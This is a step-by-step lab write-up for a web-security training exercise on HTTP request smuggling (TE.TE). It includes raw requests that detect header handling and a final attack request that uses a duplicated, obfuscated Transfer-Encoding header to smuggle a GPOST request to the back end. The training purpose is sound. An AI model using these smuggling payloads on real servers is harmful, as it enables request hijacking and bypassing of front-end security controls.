# TE.TE Lab exercise
>[!TIP] GOAL: Smuggle a request to the back-end server, so that the next request processed by the back-end server appears to use the method GPOST

## Steps
### Step 1. Detect what header the Front-end is using
![alt text](image.png)
```
POST / HTTP/1.1
Host: 0a9200c3036a2aa48249bb0300c70042.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 6
Transfer-Encoding: chunked
\r\n
3\r\n
abc\r\n
X\r\n
```
>[!WARNING] We observe that the Front-end is rejecting the request, therefore it's using Transfer-Encoding

![alt text](image-8.png)

### Step 2. Detect what header the Back-end is using
```
POST / HTTP/1.1
Host: 0a9200c3036a2aa48249bb0300c70042.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 6
Transfer-Encoding: chunked
Transfer-Encoding: abcde
\r\n
0\r\n
\r\n
X\r\n
```
>[!WARNING] We observer that 200 response, therefore Back-end is using Transfer-Encoding as well

![alt text](image-9.png)

### Step 3. Trick into a TE.CL attack
The goal is to trick one of the servers so it doesn't process the `Transfer-Encoding` header and process the `Content-Length` instead.

![alt text](image-10.png)

From the list below, use one technique.
![alt text](image-11.png)

Pick sending double `Transfer-Encoding` header and expect the request to time out. Example:
```
POST / HTTP/1.1
Host: 0a9200c3036a2aa48249bb0300c70042.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 6
Transfer-Encoding: chunked
Transfer-Encoding: abcde
\r\n
0\r\n
\r\n
X
```
Front-end:
- It accepts `Transfer-Encoding: chunked`
- Drops the `X` and forwards the request.

![alt text](image-12.png)

Back-end:
- It invalidates the two headers `Transfer-Encoding: chunked` and `Transfer-Encoding: abcde`
- It accepts `Content-Length: 6` instead.
- Since the content is of length `5` it expects the next byte, until it times out

>[!NOTE] Now, we can do a TE.CL attack instead

### Step 4. TE.CL attack
Similar to the picture below. The idea is to poison the backend and smuggle the next request.
![alt text](image-13.png)

### Attack Request
```
POST / HTTP/1.1
Host: 0a9200c3036a2aa48249bb0300c70042.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 4
Transfer-Encoding: chunked
Transfer-Encoding: abcde
\r\n
5c\r\n
GPOST / HTTP/1.1\r\n
Content-Type: application/x-www-form-urlencoded\r\n
Content-Length: 11\r\n
\r\n
x=1\r\n
0\r\n
\r\n
```

Front-end:
- It accepts `Transfer-Encoding: chunked` with content length `5c` which is the whole rest of the body content.
- The request is formwarded as above to the Back-end

Back-end:
- It discards the double header `Transfer-Encoding`
- It accepts `Content-Length: 4` which is `5c\r\n` and the rest of the content below is smuggled:
```
GPOST / HTTP/1.1\r\n
Content-Type: application/x-www-form-urlencoded\r\n
Content-Length: 11\r\n
\r\n
x=1\r\n
0\r\n
\r\n
```

### Normal Request
```
POST / HTTP/1.1
Host: 0acc006903e109a782fe7fc8005a00cd.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 7
\r\n
foo=bar
```

> [!WARNING] As a response the Back-end alerts "Unrecognized method GPOST"